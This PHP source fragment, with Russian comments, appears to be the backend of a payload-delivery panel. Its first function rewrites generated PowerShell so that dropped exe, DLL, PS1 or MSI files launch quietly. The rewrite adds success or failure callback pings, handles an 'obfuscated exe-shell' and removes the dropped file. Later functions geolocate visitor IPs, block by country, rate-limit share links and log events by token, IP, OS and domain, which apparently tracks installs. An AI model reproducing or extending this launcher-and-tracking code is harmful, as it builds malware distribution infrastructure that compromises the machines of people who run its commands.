        if (str_contains($ps, 'Remove-Item -LiteralPath $p')) {
            $ps = str_replace(
                'Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue',
                'if($c -eq 0){' . $okPing . '}else{' . $failMsi . '}Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue',
                $ps
            );
        } else {
            $ps .= ';if($c -eq 0){' . $okPing . '}else{' . $failMsi . '}';
        }
        return $ps;
    }

    if ($okPing !== '' && preg_match('/\[System\.Diagnostics\.Process\]::Start\(\$si\)\|Out-Null/', $ps)) {
        $ps = preg_replace(
            '/\[System\.Diagnostics\.Process\]::Start\(\$si\)\|Out-Null/',
            '[System.Diagnostics.Process]::Start($si)|Out-Null;' . $okPing,
            $ps,
            1
        );
        return $ps;
    }

    // Start-Process (dll / ps1): ok только если spawn не кинул.
    // -ErrorAction Stop — иначе catch не отработает при
    // $ErrorActionPreference=SilentlyContinue (non-terminating errors обходят try).
    if ($okPing !== '' && preg_match('/Start-Process\b/', $ps)) {
        $wrap = 'try{Start-Process$1 -ErrorAction Stop;$__ran=1}catch{$__ran=0};'
            . 'if($__ran -eq 1){' . $okPing . '}else{' . $failRun . '}';
        $ps = preg_replace('/Start-Process\b([^;\n]*)/', $wrap, $ps, 1);
        return $ps;
    }

    // Обфусцированный exe-шелл без явного Start — ok в конце (только exe)
    if ($okPing !== '' && $ext === 'exe') {
        $ps .= ';' . $okPing;
    }
    return $ps;
}



function share_gate_rl_file(string $shareId): string {
    $dir = CFMD_ROOT . DIRECTORY_SEPARATOR . 'storage' . DIRECTORY_SEPARATOR . '.share_rl';
    if (!is_dir($dir)) {
        @mkdir($dir, 0700, true);
    }
    $ip = get_direct_remote_addr();
    return $dir . DIRECTORY_SEPARATOR . hash('sha256', $shareId . '|' . $ip) . '.json';
}



function share_gate_throttled(string $shareId): bool {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    if ($shareId === '') {
        return true;
    }
    $f = share_gate_rl_file($shareId);
    if (!is_file($f)) {
        return false;
    }
    $j = json_decode((string)@file_get_contents($f), true);
    if (!is_array($j)) {
        return false;
    }
    if ((int)($j['lock'] ?? 0) > time()) {
        return true;
    }
    return (int)($j['n'] ?? 0) >= 10 && (time() - (int)($j['t'] ?? 0)) < 1200;
}



function share_gate_fail(string $shareId): void {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    if ($shareId === '') {
        return;
    }
    $f = share_gate_rl_file($shareId);
    $j = is_file($f) ? (json_decode((string)@file_get_contents($f), true) ?: []) : [];
    $from = (int)($j['t'] ?? 0);
    $n = (int)($j['n'] ?? 0);
    if ($from < time() - 1200) {
        $n = 0;
        $from = time();
    }
    $n++;
    @file_put_contents($f, json_encode([
        'n' => $n,
        't' => $from,
        'lock' => $n >= 10 ? time() + 1200 : 0,
    ]), LOCK_EX);
}



function share_gate_ok(string $shareId): void {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    if ($shareId === '') {
        return;
    }
    $f = share_gate_rl_file($shareId);
    if (is_file($f)) {
        @unlink($f);
    }
}



function geo_cache_lookup(string $ip): ?array {
    if ($ip === '') {
        return null;
    }
    try {
        $pdo = open_stats_pdo(false);
        $st = $pdo->prepare("SELECT country, country_code, city, updated_at FROM geo_ip_cache WHERE ip = ? LIMIT 1");
        $st->execute([$ip]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        if (!$row) {
            return null;
        }
        if (time() - (int)($row['updated_at'] ?? 0) > 14 * 86400) {
            return null;
        }
        $cc = strtolower((string)($row['country_code'] ?? ''));
        if ($cc === '') {
            return null;
        }
        return [
            'country'      => (string)($row['country'] ?? ''),
            'country_code' => $cc,
            'city'         => (string)($row['city'] ?? ''),
        ];
    } catch (Exception $e) {
        return null;
    }
}



function geo_cache_store(string $ip, array $geo): void {
    if ($ip === '') {
        return;
    }
    $cc = strtolower((string)($geo['country_code'] ?? ''));
    if ($cc === '' || $cc === 'lo') {
        return;
    }
    try {
        $pdo = open_stats_pdo(false);
        $pdo->prepare("
            INSERT INTO geo_ip_cache (ip, country, country_code, city, updated_at)
            VALUES (?,?,?,?,?)
            ON CONFLICT(ip) DO UPDATE SET
                country=excluded.country,
                country_code=excluded.country_code,
                city=excluded.city,
                updated_at=excluded.updated_at
        ")->execute([
            $ip,
            (string)($geo['country'] ?? ''),
            $cc,
            (string)($geo['city'] ?? ''),
            time(),
        ]);
    } catch (Exception $e) { cfmd_log('geo', 'geo_ip_cache insert failed', $e); }
}



function geo_from_stats_ip(PDO $pdo, string $ip): ?array {
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $st = $pdo->prepare("
                SELECT country, country_code, city
                FROM stats_ip
                WHERE ip = ? AND country_code != '' AND country_code != 'lo'
                LIMIT 1
            ");
            $st->execute([$ip]);
            $row = $st->fetch(PDO::FETCH_ASSOC);
            if ($row) {
                return [
                    'country'      => (string)($row['country'] ?? ''),
                    'country_code' => strtolower((string)($row['country_code'] ?? '')),
                    'city'         => (string)($row['city'] ?? ''),
                ];
            }
        }
    } catch (Throwable $e) {
    }
    return null;
}



/** Страна для блок-листа: заголовок CDN → кэш → прошлые логи → ip-api (только если нужно). */
function resolve_geo_for_block(PDO $pdo, string $ip, bool $allowRemote = true): array {
    if (is_private_ip($ip)) {
        return ['country' => 'Local', 'country_code' => 'lo', 'city' => 'Local'];
    }
    $cc = request_country_code_fast();
    if ($cc !== '') {
        $geo = ['country' => strtoupper($cc), 'country_code' => $cc, 'city' => ''];
        geo_cache_store($ip, $geo);
        return $geo;
    }
    $cached = geo_cache_lookup($ip);
    if ($cached) {
        return $cached;
    }
    $fromStats = geo_from_stats_ip($pdo, $ip);
    if ($fromStats && ($fromStats['country_code'] ?? '') !== '') {
        geo_cache_store($ip, $fromStats);
        return $fromStats;
    }
    if (!$allowRemote) {
        return ['country' => '', 'country_code' => '', 'city' => ''];
    }
    return get_geo($ip);
}



function stats_geo_fast(PDO $pdo, string $ip): array {
    $g = resolve_geo_for_block($pdo, $ip, false);
    return [
        'country' => (string)($g['country'] ?? ''),
        'country_code' => (string)($g['country_code'] ?? ''),
        'city' => (string)($g['city'] ?? ''),
    ];
}



function get_geo($ip) {
    if (is_private_ip($ip)) {
        return ['country' => 'Local', 'country_code' => 'lo', 'city' => 'Local'];
    }

    $cached = geo_cache_lookup((string)$ip);
    if ($cached) {
        return $cached;
    }

    // Non-blocking socket запрос с таймаутом 2 сек
    $host = 'ip-api.com';
    $path = "/json/{$ip}?fields=country,countryCode,city,status";

    $sock = @fsockopen($host, 80, $errno, $errstr, 2);
    if (!$sock) return ['country' => 'Unknown', 'country_code' => '', 'city' => ''];

    stream_set_timeout($sock, 2);
    fwrite($sock, "GET {$path} HTTP/1.0\r\nHost: {$host}\r\nConnection: close\r\n\r\n");

    $raw = '';
    while (!feof($sock)) {
        $chunk = fread($sock, 4096);
        if ($chunk === false) break;
        $raw .= $chunk;
        $info = stream_get_meta_data($sock);
        if ($info['timed_out']) break;
    }
    fclose($sock);

    // Отрезаем HTTP-заголовки
    $body = strstr($raw, "\r\n\r\n");
    if (!$body) return ['country' => 'Unknown', 'country_code' => '', 'city' => ''];
    $body = ltrim($body, "\r\n");

    $data = json_decode($body, true);
    if (!$data || ($data['status'] ?? '') !== 'success') {
        return ['country' => 'Unknown', 'country_code' => '', 'city' => ''];
    }
    $geo = [
        'country'      => $data['country']     ?? 'Unknown',
        'country_code' => strtolower($data['countryCode'] ?? ''),
        'city'         => $data['city']        ?? '',
    ];
    geo_cache_store((string)$ip, $geo);
    return $geo;
}



function log_event(string $token, string $event, string $ip, string $session_id = '', string $domain = '', string $os = '') {
    $pdo = open_stats_pdo(false);
    if (stream_country_is_blocked($pdo, $token, $ip)) {
        return;
    }
    $geo = get_geo($ip);
    $domain = $domain !== '' ? normalize_stat_domain($domain) : resolve_request_stat_domain();
    $os = $os !== '' ? $os : resolve_request_stat_os();
    db_retry(function () use ($pdo, $token, $event, $ip, $geo, $session_id, $domain, $os) {
        $stmt = $pdo->prepareCached("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os) VALUES (?,?,?,?,?,?,?,?,?)");
        $stmt->execute([$token, $event, $ip, $geo['country'], $geo['country_code'], $geo['city'], $session_id, $domain, $os]);
        if (function_exists('stats_agg_touch')) {
            stats_agg_touch($pdo, $token, $event, [
                'ip' => $ip,
                'country' => $geo['country'] ?? '',
                'country_code' => $geo['country_code'] ?? '',
                'city' => $geo['city'] ?? '',
                'domain' => $domain,
                'os' => $os,
            ]);
        }
    }, 'log_event');
}
